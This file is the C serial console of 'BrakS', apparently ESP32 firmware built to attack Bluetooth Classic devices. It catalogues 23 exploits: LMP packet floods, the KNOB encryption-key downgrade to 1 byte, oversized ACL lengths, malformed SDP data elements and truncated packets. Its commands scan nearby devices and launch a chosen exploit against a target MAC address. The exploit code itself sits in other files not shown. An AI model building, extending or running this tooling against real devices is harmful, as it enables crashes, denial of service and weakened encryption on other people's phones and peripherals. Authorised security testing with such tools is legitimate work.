/*
 * BrakS (Braktooth Standalone)
 * Copyright (c) 2026 W0rthlessS0ul
 *
 * This program is free software; you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation; version 2 of the License.
 */

#include "serial_cli.h"

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>

#include "driver/uart.h"
#include "esp_coexist.h"
#include "esp_spi_flash.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "configs.h"
#include "exploits.h"
#include "hci_cmd.h"
#include "packet_engine.h"

#define CLI_COL_WIDTH   22
#define CLI_BUF_SIZE    256
#define CLI_MAX_ARGS    15

#define C_RESET         "\033[0m"
#define C_SILVER        "\033[1;38;2;208;215;222m"
#define C_RED           "\033[1;38;2;248;81;73m"
#define C_GREEN         "\033[38;2;63;185;80m"
#define C_TEAL          "\033[38;2;0;191;165m"
#define C_GRAY          "\033[38;2;139;148;158m"

typedef struct {
    uint8_t     id;
    const char *alias;
    const char *name;
} exploit_meta_t;

static const exploit_meta_t k_exploits[] = {
    { 0, "aurand",       "Floods the target with unsolicited LMP_au_rand requests on every RX packet" },
    { 1, "dupencap",     "Injects a duplicate LMP_encapsulated_payload packet during LMP pairing" },
    { 2, "dupiocap",     "Injects a duplicate LMP_io_capability_req packet during SSP pairing" },
    { 3, "featpingpong", "Floods the target with LMP_features_req_ext requests on every RX packet" },
    { 4, "featflood",    "Floods the target with unsolicited LMP_features_res responses on every RX packet" },
    { 5, "invpageexec",  "Sets invalid page 0x62 and an arbitrary address in LMP_features_res_ext" },
    { 6, "invmaxslot",   "Sets LT_ADDR to 0 and packet type to HV1 in LMP_max_slot packets" },
    { 7, "invsetupcomp", "Sends premature LMP_setup_complete and replaces LMP_features_req_ext with an invalid opcode" },
    { 8, "invtimingacc", "Replaces LMP_timing_accuracy_res header and opcode with invalid values" },
    { 9, "knob",         "Forces encryption key entropy negotiation down to 1 byte during LMP pairing" },
    { 10, "autorateovf",  "Sets an oversized ACL length in LMP_auto_rate packets" },
    { 11, "invtransport", "Spoofs LT_ADDR to 4 and packet type to DH1 on extended LMP packets" },
    { 12, "maxslotovf",   "Sets an oversized ACL length in LMP_max_slot packets" },
    { 13, "lmp2dh1ovf",   "Converts L2CAP packets into oversized LMP payloads over the 2-DH1 channel" },
    { 14, "lmpdm1ovf",    "Sets an oversized ACL length in LMP_packet_type_table_req over DM1" },
    { 15, "invstopenc",   "Replaces LMP_max_slot with invalid opcode 66 after role switch" },
    { 16, "pagescandis",  "Sets an oversized ACL length and corrupts flow control in LMP_timing_accuracy_req" },
    { 17, "duphostconn",  "Injects a duplicate LMP_host_connection_req packet during connection setup" },
    { 18, "sdpoversize",  "Sets an invalid oversized Data Element size in SDP Service Search Attribute requests" },
    { 19, "sdpunktype",   "Sets an unknown Data Element type in SDP Service Search Attribute requests" },
    { 20, "trunclmpacc",  "Replaces LMP_auto_rate with a truncated 1-byte LMP_accepted packet" },
    { 21, "truncscolink", "Replaces LMP_max_slot_req with a truncated 2-byte LMP_SCO_link_req packet" },
    { 22, "wrongencap",   "Corrupts encapsulated payload bytes in extended LMP packets during pairing" },
};

static exploit_args_t s_cli_args = {0};

static void print_banner(void)
{
    printf("\n"
       C_SILVER " /$$$$$$$                     /$$      " C_RED "  /$$$$$$ \n"
       C_SILVER "| $$__  $$                   | $$      " C_RED " /$$__  $$\n"
       C_SILVER "| $$  \\ $$  /$$$$$$  /$$$$$$ | $$   /$$" C_RED "| $$  \\__/\n"
       C_SILVER "| $$$$$$$  /$$__  $$|____  $$| $$  /$$/" C_RED "|  $$$$$$ \n"
       C_SILVER "| $$__  $$| $$  \\__/ /$$$$$$$| $$$$$$/ " C_RED " \\____  $$\n"
       C_SILVER "| $$  \\ $$| $$      /$$__  $$| $$_  $$ " C_RED " /$$  \\ $$\n"
       C_SILVER "| $$$$$$$/| $$     |  $$$$$$$| $$ \\  $$" C_RED "|  $$$$$$/\n"
       C_SILVER "|_______/ |__/      \\_______/|__/  \\__/" C_RED " \\______/ \n"
       C_GRAY   "        https://github.com/W0rthlessS0ul\n\n" C_RESET);
}

static void print_cmd(const char *cmd, const char *desc)
{
    printf("  " C_TEAL "%-*s" C_RESET " %s\n", CLI_COL_WIDTH, cmd, desc);
}

static bool parse_mac_str(const char *str, uint8_t mac[6])
{
    unsigned int b[6];
    int n = 0;
    if (sscanf(str, "%2x:%2x:%2x:%2x:%2x:%2x%n",
               &b[0], &b[1], &b[2], &b[3], &b[4], &b[5], &n) != 6 || str[n] != '\0') {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        mac[i] = (uint8_t)b[i];
    }
    return true;
}

static int resolve_exploit_id(const char *arg)
{
    char *endptr = NULL;
    long val = strtol(arg, &endptr, 10);
    if (endptr && *endptr == '\0') {
        if (val >= 0 && val < (long)(sizeof(k_exploits) / sizeof(k_exploits[0]))) {
            return (int)val;
        }
        return -1;
    }

    for (size_t i = 0; i < sizeof(k_exploits) / sizeof(k_exploits[0]); i++) {
        if (strcasecmp(arg, k_exploits[i].alias) == 0) {
            return (int)k_exploits[i].id;
        }
    }
    return -1;
}

static void print_exploit_list(void)
{
    printf("\n");
    for (size_t i = 0; i < sizeof(k_exploits) / sizeof(k_exploits[0]); i++) {
        char label[32];
        snprintf(label, sizeof(label), "%u (%s)", k_exploits[i].id, k_exploits[i].alias);
        print_cmd(label, k_exploits[i].name);
    }
    printf("\n  Usage: attack <id|name> <mac>\n\n");
}

static void handle_scan(void)
{
    if (exploit_active) {
        printf("  " C_RED "Stop active attack before scanning\n" C_RESET);
        return;
    }

    printf("\n  Scanning Bluetooth Classic devices...\n");
    printf("  " C_GRAY "(SoftAP paused during inquiry)\n" C_RESET);
    esp_wifi_stop();
    esp_coex_preference_set(ESP_COEX_PREFER_BT);

    HCI_Inquiry();

    esp_coex_preference_set(ESP_COEX_PREFER_WIFI);
    esp_wifi_start();
    esp_wifi_set_protocol(ESP_IF_WIFI_AP, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G);
    esp_wifi_set_bandwidth(ESP_IF_WIFI_AP, WIFI_BW_HT20);
    esp_wifi_set_max_tx_power(60);
    esp_wifi_set_ps(WIFI_PS_MIN_MODEM);

    printf("\n  Found %u device(s)\n\n", g_scan_device_count);
    if (g_scan_device_count == 0) {
        return;
    }

    printf("  +-------------------+-------+--------+------------------------------+\n");
    printf("  |        MAC        | RSSI  |  CoD   |             Name             |\n");
    printf("  +-------------------+-------+--------+------------------------------+\n");

    for (uint16_t i = 0; i < g_scan_device_count; i++) {
        char rssi_buf[8];
        if (g_scan_devices[i].rssi != -127) {
            snprintf(rssi_buf, sizeof(rssi_buf), "%d", g_scan_devices[i].rssi);
        } else {
            snprintf(rssi_buf, sizeof(rssi_buf), "N/A");
        }

        char name_buf[31];
        const char *raw_name = g_scan_devices[i].name[0] ? g_scan_devices[i].name : "Unknown";
        if (strlen(raw_name) > 28) {
            snprintf(name_buf, sizeof(name_buf), "%.25s...", raw_name);
        } else {
            snprintf(name_buf, sizeof(name_buf), "%s", raw_name);
        }

        printf("  | %02X:%02X:%02X:%02X:%02X:%02X | %-5s | %06X | %-28s |\n",
               g_scan_devices[i].mac[0], g_scan_devices[i].mac[1], g_scan_devices[i].mac[2],
               g_scan_devices[i].mac[3], g_scan_devices[i].mac[4], g_scan_devices[i].mac[5],
               rssi_buf,
               g_scan_devices[i].cod,
               name_buf);
    }

    printf("  +-------------------+-------+--------+------------------------------+\n\n");
}

static void handle_attack(char **args, int argc)
{
    if (argc == 1) {
        print_exploit_list();
        return;
    }

    if (exploit_active) {
        printf("  " C_RED "Attack already running. Use 'stop' first\n" C_RESET);
        return;
    }

    int id = resolve_exploit_id(args[1]);
    if (id < 0) {
        printf("  " C_RED "Unknown exploit '%s'. Type 'attack' for list\n" C_RESET, args[1]);
        return;
    }

    uint8_t mac[6];
    if (argc < 3 || !parse_mac_str(args[2], mac)) {
        printf("  " C_RED "Usage: attack <id|name> <XX:XX:XX:XX:XX:XX>\n" C_RESET);
        return;
    }

    s_cli_args.id = (uint8_t)id;
    memcpy(s_cli_args.mac, mac, 6);
    exploit_active = true;

    if (xTaskCreatePinnedToCore(exploit_exec, "exploit_exec", 8192, &s_cli_args, 3, NULL, 1) != pdPASS) {
        exploit_active = false;
        printf("  " C_RED "Failed to create exploit task\n" C_RESET);
        return;
    }

    bt_log_out("[BrakS][*] Starting %s\n", k_exploits[id].alias);
}

static void handle_info(void)
{
    esp_chip_info_t chip;
    esp_chip_info(&chip);

    printf("\n");
    printf("  Chip             ESP32 rev%d (%d cores)\n", chip.revision, chip.cores);
    printf("  Flash size       %u MB\n", (unsigned)(spi_flash_get_chip_size() / (1024 * 1024)));
    printf("  Free heap        %u bytes\n", (unsigned)esp_get_free_heap_size());
    printf("  Uptime           %lld s\n", (long long)(esp_timer_get_time() / 1000000LL));
    printf("  SoftAP           Enabled (SSID: %s)\n\n", ap_ssid);
}

static int tokenize_command(char *line, char *args[CLI_MAX_ARGS])
{
    int argc = 0;
    char *p = line;

    while (*p && argc < CLI_MAX_ARGS) {
        while (*p == ' ' || *p == '\t') p++;
        if (*p == '\0') break;

        if (*p == '"') {
            p++;
            args[argc++] = p;
            while (*p && *p != '"') p++;
            if (*p == '"') *p++ = '\0';
        } else {
            args[argc++] = p;
            while (*p && *p != ' ' && *p != '\t') p++;
            if (*p) *p++ = '\0';
        }
    }
    return argc;
}

static void execute_command(char *line)
{
    char *args[CLI_MAX_ARGS];
    int argc = tokenize_command(line, args);
    if (argc == 0) return;

    if (strcasecmp(args[0], "help") == 0 || strcmp(args[0], "?") == 0) {
        printf("\n");
        print_cmd("attack", "Start attacks");
        print_cmd("stop", "Stop active attack");
        print_cmd("scan", "Scan nearby Bluetooth devices");
        print_cmd("info", "System information");
        print_cmd("logo", "Show banner");
        print_cmd("reboot", "Restart device");
        print_cmd("help", "Show this help");
        printf("\n");
    } else if (strcasecmp(args[0], "attack") == 0 || strcasecmp(args[0], "start") == 0) {
        handle_attack(args, argc);
    } else if (strcasecmp(args[0], "stop") == 0) {
        if (exploit_active) {
            exploit_active = false;
            bt_log_out("[BrakS] Stopping attack...\n");
        } else {
            printf("  No active attack\n");
        }
    } else if (strcasecmp(args[0], "scan") == 0) {
        handle_scan();
    } else if (strcasecmp(args[0], "info") == 0) {
        handle_info();
    } else if (strcasecmp(args[0], "logo") == 0) {
        print_banner();
    } else if (strcasecmp(args[0], "reboot") == 0) {
        printf("  Rebooting...\n");
        vTaskDelay(pdMS_TO_TICKS(100));
        esp_restart();
    } else {
        printf("  Unknown command '%s'. Type 'help'\n", args[0]);
    }
}

static void serial_cli_task(void *arg)
{
    (void)arg;
    char buf[CLI_BUF_SIZE];
    size_t len = 0;
    bool prev_cr = false;

    vTaskDelay(pdMS_TO_TICKS(300));
    print_banner();
    printf(C_TEAL "$ " C_RESET);
    fflush(stdout);

    while (1) {
        uint8_t ch = 0;
        int rx = uart_read_bytes(UART_NUM_0, &ch, 1, pdMS_TO_TICKS(50));
        if (rx <= 0) continue;

        if (ch == '\r' || ch == '\n') {
            if (ch == '\n' && prev_cr) {
                prev_cr = false;
                continue;
            }
            prev_cr = (ch == '\r');

            printf("\n");
            if (len > 0) {
                buf[len] = '\0';
                execute_command(buf);
                len = 0;
            }
            printf(C_TEAL "$ " C_RESET);
            fflush(stdout);
        } else if (ch == '\b' || ch == 0x7F) {
            prev_cr = false;
            if (len > 0) {
                len--;
                printf("\b \b");
                fflush(stdout);
            }
        } else if (ch >= 0x20 && len + 1 < sizeof(buf)) {
            prev_cr = false;
            buf[len++] = (char)ch;
            putchar((char)ch);
            fflush(stdout);
        }
    }
}

void serial_cli_init(void)
{
    uart_driver_install(UART_NUM_0, 256, 1024, 0, NULL, 0);
    xTaskCreatePinnedToCore(serial_cli_task, "serial_cli", 4096, NULL, 2, NULL, 1);
}